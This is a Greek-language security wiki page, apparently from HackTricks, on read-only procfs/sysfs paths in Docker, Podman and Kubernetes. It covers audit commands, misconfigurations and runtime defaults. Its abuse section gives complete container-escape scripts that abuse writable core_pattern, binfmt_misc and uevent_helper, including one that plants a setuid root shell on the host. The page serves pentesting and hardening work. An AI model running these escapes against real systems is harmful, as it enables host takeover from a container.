# <span class="translation-source-anchor" id="read-only-system-paths"></span>Διαδρομές συστήματος μόνο για ανάγνωση

{{#include ../../../../banners/hacktricks-training.md}}

Οι διαδρομές συστήματος μόνο για ανάγνωση αποτελούν ξεχωριστή προστασία από τις διαδρομές που αποκρύπτονται. Αντί να αποκρύπτει πλήρως μια διαδρομή, το περιβάλλον εκτέλεσης την καθιστά ορατή, αλλά την προσαρτά μόνο για ανάγνωση. Αυτό είναι συνηθισμένο σε επιλεγμένες τοποθεσίες procfs και sysfs, όπου η πρόσβαση για ανάγνωση μπορεί να είναι αποδεκτή ή λειτουργικά απαραίτητη, ενώ οι εγγραφές θα ήταν υπερβολικά επικίνδυνες.

Ο σκοπός είναι σαφής: πολλές διεπαφές του πυρήνα γίνονται πολύ πιο επικίνδυνες όταν επιτρέπουν εγγραφή. Μια προσάρτηση μόνο για ανάγνωση δεν εξαλείφει κάθε δυνατότητα αναγνώρισης, αλλά εμποδίζει έναν παραβιασμένο φόρτο εργασίας να τροποποιήσει, μέσω αυτής της διαδρομής, τα υποκείμενα αρχεία που σχετίζονται με τον πυρήνα.

## <span class="translation-source-anchor" id="operation"></span>Λειτουργία

Τα περιβάλλοντα εκτέλεσης συχνά επισημαίνουν τμήματα της προβολής proc/sys ως μόνο για ανάγνωση. Ανάλογα με το περιβάλλον εκτέλεσης και τον κεντρικό υπολογιστή, αυτές μπορεί να περιλαμβάνουν διαδρομές όπως:

- `/proc/sys`
- `/proc/sysrq-trigger`
- `/proc/irq`
- `/proc/bus`

Η πραγματική λίστα διαφέρει, αλλά το μοντέλο είναι το ίδιο: επιτρέπεται η ορατότητα όπου χρειάζεται και, από προεπιλογή, απαγορεύεται η τροποποίηση.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab"></span>Εργαστήριο

Επιθεωρήστε τη λίστα διαδρομών μόνο για ανάγνωση που έχει δηλώσει το Docker:

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'
```

Επιθεωρήστε την προσαρτημένη προβολή proc/sys μέσα από το κοντέινερ:

```bash
mount | grep -E '/proc|/sys'
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head
find /sys -maxdepth 3 -writable 2>/dev/null | head
```

## <span class="translation-source-anchor" id="security-impact"></span>Επιπτώσεις στην ασφάλεια

Οι διαδρομές συστήματος μόνο για ανάγνωση περιορίζουν ένα μεγάλο σύνολο καταχρήσεων που μπορούν να επηρεάσουν τον κεντρικό υπολογιστή. Ακόμη κι όταν ένας εισβολέας μπορεί να επιθεωρήσει τα procfs ή sysfs, η αδυναμία εγγραφής σε αυτά καταργεί πολλές άμεσες οδούς τροποποίησης που αφορούν παραμέτρους του πυρήνα, χειριστές σφαλμάτων κατάρρευσης, βοηθητικά προγράμματα φόρτωσης αρθρωμάτων ή άλλες διεπαφές ελέγχου. Η έκθεση δεν εξαλείφεται, αλλά γίνεται δυσκολότερη η μετάβαση από την αποκάλυψη πληροφοριών στην άσκηση επιρροής στον κεντρικό υπολογιστή.

## <span class="translation-source-anchor" id="misconfigurations"></span>Λανθασμένες ρυθμίσεις

Τα κύρια σφάλματα είναι η άρση της απόκρυψης ευαίσθητων διαδρομών ή η επαναπροσάρτησή τους με δικαιώματα ανάγνωσης-εγγραφής, η απευθείας έκθεση περιεχομένου proc/sys του κεντρικού υπολογιστή μέσω εγγράψιμων προσαρτήσεων bind ή η χρήση προνομιακών λειτουργιών που ουσιαστικά παρακάμπτουν τις ασφαλέστερες προεπιλεγμένες ρυθμίσεις του περιβάλλοντος εκτέλεσης. Στο Kubernetes, τα `procMount: Unmasked` και οι προνομιακοί φόρτοι εργασίας συνυπάρχουν συχνά με ασθενέστερη προστασία proc.<sup>[[2]](#references)</sup> Ένα άλλο συνηθισμένο λειτουργικό σφάλμα είναι η υπόθεση ότι, επειδή το περιβάλλον εκτέλεσης συνήθως προσαρτά αυτές τις διαδρομές μόνο για ανάγνωση, όλοι οι φόρτοι εργασίας εξακολουθούν να κληρονομούν αυτή την προεπιλεγμένη ρύθμιση.

## <span class="translation-source-anchor" id="abuse"></span>Κατάχρηση

Αν η προστασία είναι ασθενής, ξεκινήστε αναζητώντας εγγράψιμες καταχωρίσεις proc/sys:

```bash
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50   # Find writable kernel tunables reachable from the container
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50        # Find writable sysfs entries that may affect host devices or kernel state
```

Όταν υπάρχουν εγγράψιμες καταχωρίσεις, οι σημαντικότερες διαδρομές για περαιτέρω διερεύνηση περιλαμβάνουν:

```bash
cat /proc/sys/kernel/core_pattern 2>/dev/null        # Crash handler path; writable access can lead to host code execution after a crash
cat /proc/sys/kernel/modprobe 2>/dev/null            # Kernel module helper path; useful to evaluate helper-path abuse opportunities
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null      # Whether binfmt_misc is active; writable registration may allow interpreter-based code execution
cat /proc/sys/vm/panic_on_oom 2>/dev/null            # Global OOM handling; useful for evaluating host-wide denial-of-service conditions
cat /sys/kernel/uevent_helper 2>/dev/null            # Helper executed for kernel uevents; writable access can become host code execution
```

Τι μπορούν να αποκαλύψουν αυτές οι εντολές:

- Οι εγγράψιμες καταχωρίσεις στο `/proc/sys` συχνά σημαίνουν ότι το κοντέινερ μπορεί να τροποποιήσει τη συμπεριφορά του πυρήνα του κεντρικού υπολογιστή και όχι απλώς να την επιθεωρήσει.
- Το `core_pattern` είναι ιδιαίτερα σημαντικό, επειδή μια εγγράψιμη τιμή που αφορά τον κεντρικό υπολογιστή μπορεί να μετατραπεί σε οδό εκτέλεσης κώδικα στον κεντρικό υπολογιστή, αν καταρρεύσει μια διεργασία αφού οριστεί ένας χειριστής διοχέτευσης.
- Το `modprobe` αποκαλύπτει το βοηθητικό πρόγραμμα που χρησιμοποιεί ο πυρήνας για λειτουργίες σχετικές με τη φόρτωση αρθρωμάτων· αποτελεί κλασικό στόχο υψηλής αξίας όταν είναι εγγράψιμο.
- Το `binfmt_misc` δείχνει αν είναι δυνατή η καταχώριση προσαρμοσμένων διερμηνευτών. Αν η καταχώριση είναι εγγράψιμη, αυτό μπορεί να αποτελέσει μηχανισμό εκτέλεσης και όχι απλώς διαρροή πληροφοριών.
- Το `panic_on_oom` ελέγχει μια απόφαση του πυρήνα που αφορά ολόκληρο τον κεντρικό υπολογιστή και μπορεί επομένως να μετατρέψει την εξάντληση πόρων σε άρνηση υπηρεσίας στον κεντρικό υπολογιστή.
- Το `uevent_helper` είναι ένα από τα σαφέστερα παραδείγματα εγγράψιμης διαδρομής βοηθητικού προγράμματος sysfs που οδηγεί σε εκτέλεση στο περιβάλλον του κεντρικού υπολογιστή.

Ενδιαφέροντα ευρήματα είναι οι εγγράψιμες ρυθμίσεις proc ή οι καταχωρίσεις sysfs που είναι ορατές στον κεντρικό υπολογιστή και κανονικά θα έπρεπε να είναι μόνο για ανάγνωση. Σε αυτό το σημείο, ο φόρτος εργασίας έχει περάσει από την περιορισμένη οπτική ενός κοντέινερ σε ουσιαστική δυνατότητα επηρεασμού του πυρήνα.

### <span class="translation-source-anchor" id="full-example-core_pattern-host-escape"></span>Πλήρες παράδειγμα: διαφυγή από τον κεντρικό υπολογιστή μέσω του `core_pattern`

Αν το `/proc/sys/kernel/core_pattern` είναι εγγράψιμο μέσα από το κοντέινερ και δείχνει στην οπτική του πυρήνα του κεντρικού υπολογιστή, μπορεί να γίνει κατάχρησή του για την εκτέλεση ενός ωφέλιμου φορτίου μετά από κατάρρευση:

```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
  char buf[1];
  for (int i = 0; i < 100; i++) buf[i] = 1;
  return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```

Αν η διαδρομή όντως φτάνει στον πυρήνα του κεντρικού υπολογιστή, το ωφέλιμο φορτίο εκτελείται στον κεντρικό υπολογιστή και αφήνει πίσω του ένα κέλυφος setuid.

### <span class="translation-source-anchor" id="full-example-binfmt_misc-registration"></span>Πλήρες παράδειγμα: καταχώριση στο `binfmt_misc`

Αν το `/proc/sys/fs/binfmt_misc/register` είναι εγγράψιμο, μια καταχώριση προσαρμοσμένου διερμηνευτή μπορεί να επιτρέψει την εκτέλεση κώδικα όταν εκτελεστεί το αντίστοιχο αρχείο:

```bash
mount | grep binfmt_misc || mount -t binfmt_misc binfmt_misc /proc/sys/fs/binfmt_misc
cat <<'EOF' > /tmp/h
#!/bin/sh
id > /tmp/binfmt.out
EOF
chmod +x /tmp/h
printf ':hack:M::HT::/tmp/h:\n' > /proc/sys/fs/binfmt_misc/register
printf 'HT' > /tmp/test.ht
chmod +x /tmp/test.ht
/tmp/test.ht
cat /tmp/binfmt.out
```

Σε ένα εγγράψιμο `binfmt_misc` που είναι ορατό στον κεντρικό υπολογιστή, το αποτέλεσμα είναι η εκτέλεση κώδικα στη διαδρομή διερμηνευτή που ενεργοποιεί ο πυρήνας.

### <span class="translation-source-anchor" id="full-example-uevent_helper"></span>Πλήρες παράδειγμα: `uevent_helper`

Αν το `/sys/kernel/uevent_helper` είναι εγγράψιμο, ο πυρήνας μπορεί να καλέσει ένα βοηθητικό πρόγραμμα από διαδρομή του κεντρικού υπολογιστή όταν ενεργοποιηθεί ένα αντίστοιχο συμβάν:

```bash
cat <<'EOF' > /tmp/evil-helper
#!/bin/sh
id > /tmp/uevent.out
EOF
chmod +x /tmp/evil-helper
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
echo "$overlay/tmp/evil-helper" > /sys/kernel/uevent_helper
echo change > /sys/class/mem/null/uevent
cat /tmp/uevent.out
```

Αυτό είναι τόσο επικίνδυνο επειδή η διαδρομή του βοηθητικού προγράμματος επιλύεται από την οπτική του συστήματος αρχείων του κεντρικού υπολογιστή και όχι σε ένα ασφαλές περιβάλλον αποκλειστικά για το κοντέινερ.

## <span class="translation-source-anchor" id="checks"></span>Έλεγχοι

Αυτοί οι έλεγχοι καθορίζουν αν η έκθεση των procfs/sysfs είναι μόνο για ανάγνωση όπου αναμένεται και αν ο φόρτος εργασίας μπορεί ακόμη να τροποποιήσει ευαίσθητες διεπαφές του πυρήνα.

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'   # Runtime-declared read-only paths
mount | grep -E '/proc|/sys'                                      # Actual mount options
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head           # Writable procfs tunables
find /sys -maxdepth 3 -writable 2>/dev/null | head                # Writable sysfs paths
```

Τι έχει ενδιαφέρον εδώ:

- Ένας συνήθης, ενισχυμένος ως προς την ασφάλεια φόρτος εργασίας θα πρέπει να εκθέτει ελάχιστες εγγράψιμες καταχωρίσεις proc/sys.
- Οι εγγράψιμες διαδρομές στο `/proc/sys` είναι συχνά σημαντικότερες από τη συνήθη πρόσβαση μόνο για ανάγνωση.
- Αν ο χρόνος εκτέλεσης αναφέρει ότι μια διαδρομή είναι μόνο για ανάγνωση, αλλά στην πράξη είναι εγγράψιμη, εξετάστε προσεκτικά τη διάδοση προσαρτήσεων, τις προσαρτήσεις bind και τις ρυθμίσεις προνομίων.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Προεπιλεγμένες ρυθμίσεις χρόνου εκτέλεσης

| Χρόνος εκτέλεσης / πλατφόρμα | Προεπιλεγμένη κατάσταση | Προεπιλεγμένη συμπεριφορά | Συνήθεις χειροκίνητες αποδυναμώσεις |
| --- | --- | --- | --- |
| Docker Engine | Ενεργοποιημένο από προεπιλογή | Το Docker ορίζει μια προεπιλεγμένη λίστα διαδρομών μόνο για ανάγνωση για ευαίσθητες εγγραφές του proc | έκθεση προσαρτήσεων proc/sys του κεντρικού υπολογιστή, `--privileged` |
| Podman | Ενεργοποιημένο από προεπιλογή | Το Podman εφαρμόζει προεπιλεγμένες διαδρομές μόνο για ανάγνωση, εκτός αν χαλαρώσουν ρητά οι περιορισμοί | `--security-opt unmask=ALL`, εκτεταμένες προσαρτήσεις κεντρικού υπολογιστή, `--privileged` |
| Kubernetes | Κληρονομεί τις προεπιλογές του περιβάλλοντος εκτέλεσης | Χρησιμοποιεί το μοντέλο διαδρομών μόνο για ανάγνωση του υποκείμενου περιβάλλοντος εκτέλεσης, εκτός αν αυτό αποδυναμωθεί από τις ρυθμίσεις του Pod ή από προσαρτήσεις του κεντρικού υπολογιστή | `procMount: Unmasked`, προνομιακά workloads, εγγράψιμες προσαρτήσεις proc/sys του κεντρικού υπολογιστή |
| containerd / CRI-O στο Kubernetes | Προεπιλογή περιβάλλοντος εκτέλεσης | Συνήθως βασίζεται στις προεπιλογές OCI/περιβάλλοντος εκτέλεσης | ίδιο με τη γραμμή του Kubernetes· οι άμεσες αλλαγές στη διαμόρφωση του περιβάλλοντος εκτέλεσης μπορούν να αποδυναμώσουν τη συμπεριφορά |

Το βασικό σημείο είναι ότι οι διαδρομές συστήματος μόνο για ανάγνωση είναι συνήθως ενεργές από προεπιλογή στο περιβάλλον εκτέλεσης, αλλά είναι εύκολο να παρακαμφθούν με προνομιακές λειτουργίες ή προσαρτήσεις bind του κεντρικού υπολογιστή.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Προδιαγραφή περιβάλλοντος εκτέλεσης OCI: Διαμόρφωση κοντέινερ Linux (maskedPaths / readonlyPaths)](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md)
- [2] [Αναφορά API Kubernetes: Pod v1 (SecurityContext.procMount)](https://kubernetes.io/docs/reference/kubernetes-api/workload-resources/pod-v1/)

{{#include ../../../../banners/hacktricks-training.md}}
